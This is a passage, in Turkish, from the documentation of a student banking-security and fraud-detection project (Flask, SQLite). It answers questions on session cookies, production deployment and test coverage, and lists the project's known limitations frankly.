Geçmiş yoksa kişisel medyan hesaplanamaz; en az 3 işlem yoksa oran 1 (nötr) kabul edilir. Bu yüzden ilk günlerde tespit zayıftır; kural ve model daha çok hız/küçük online işlem gibi geçmiş gerektirmeyen özelliklere dayanır.

**30. Neden SQLite ve Flask geliştirme sunucusu? Üretimde ne değişir?**
Ders projesi, kurulum kolaylığı (tek tıkla, sunucu kurmadan) öncelikti. Üretimde: PostgreSQL, gunicorn/waitress + nginx ile HTTPS, `SESSION_COOKIE_SECURE=1`, oturum ve engel bilgileri için Redis, anahtarlar için KMS, merkezi log toplama.

**31. Oturum çerezi şifreli mi? Kullanıcı rolünü çerezde değiştirebilir mi?**
Flask oturum çerezi gizli anahtarla **imzalı**, şifreli değil: içi okunabilir ama değiştirilemez (imza bozulur). Rol çerezde değil veritabanında tutuluyor; her istekte kullanıcı veritabanından yükleniyor. Çerezde hassas bilgi saklamıyoruz.

**32. Testleriniz neyi garanti ediyor, neyi etmiyor?**
82 test, her güvenlik gereksiniminin **bizim düşündüğümüz saldırılara** karşı çalıştığını ve kalite eşiklerinin korunduğunu garanti eder; kod değiştikçe gerilemeyi yakalar. Düşünmediğimiz saldırıları veya kütüphanelerdeki açıkları garanti etmez; bunun için bağımsız sızma testi ve bağımlılık taraması gerekir.

---

## 10. Bilinen eksikler ve dürüst değerlendirme

**Proje iyi neyi yapıyor:**
- 14 güvenlik gereksiniminin hepsi uygulanmış ve otomatik testle doğrulanmış; simülasyon gerçek HTTP akışıyla (CSRF açık) yapılmış.
- Tespit sistemi açıklanabilir; eğitim/uygulama tutarlı; test seti dürüstçe ayrılmış; accuracy tuzağı açıkça gösterilmiş; hatalar analiz edilmiş.
- Tek tıkla kurulum, internetsiz çalışma, tekrarlanabilir sonuçlar.

**Eksikler ve sınırlılıklar:**
1. **Sentetik veri:** En büyük sınırlılık. Senaryoları biz yazdık; model bunları öğrendi. Gerçek dünyadaki başarı daha düşük olacaktır. Fatura modelinin F1 = 1,0 alması gerçekçi değil, problemin sentetik veride kolay olduğunu gösterir.
2. **Rastgele bölme:** Zaman bazlı bölme ve kullanıcı bazlı bölme daha gerçekçi olurdu.
3. **"Yaşadığı şehir" özelliği** eğitimde kullanıcının tüm işlemlerinden hesaplanıyor (küçük geleceğe bakma).
4. **Hash zinciri:** Kuyruk silme ve zincirin yeniden hesaplanması tespit edilmez (anahtarsız hash, harici çapa yok).
5. **Hesap kilidi** DoS amaçlı kötüye kullanılabilir; CAPTCHA/artan gecikme yok.
6. **IP tabanlı engel** NAT ve botnet karşısında sınırlı; ters vekil arkasında `ProxyFix` gerekir.
7. **TOTP:** Kodun 30 sn içinde tekrar kullanımı engellenmez; kurtarma kodları yok.
8. **Anahtar yönetimi:** Fernet anahtarı uygulamayla aynı makinede; rotasyon yok.
9. **Dosya yükleme:** İçerik taraması (antivirüs, PDF içi JS) yok.
10. **Ölçek:** SQLite + geliştirme sunucusu; özellik hesabı Python döngüsüyle (büyük veride yavaş).
11. **Model yaşam döngüsü:** Geri bildirimler toplanıyor ama otomatik yeniden eğitim ve drift izleme yok.
12. **HTTPS** yerel çalışmada yok; üretim için ters vekil gerekli.
13. **E-posta/SMS bildirimi** yok; uyarılar yalnızca uygulama içinde.

**Sonuç olarak:** Proje, bir dönem projesi kapsamında güvenli tasarım ilkelerinin ve açıklanabilir anomali tespitinin birlikte nasıl uygulanacağını gösteriyor. Rakamlar gerçek çıktılardan geliyor (`reports/`) ve sınırlılıkları saklamıyoruz. Hocanın "bu gerçekte çalışır mı?" sorusuna dürüst cevap: **"Mimari ve yöntemler gerçek sistemlerdekilerle aynı; ama bu sayıları gerçek bir bankada beklemek için gerçek veriyle yeniden eğitim ve doğrulama şart."**
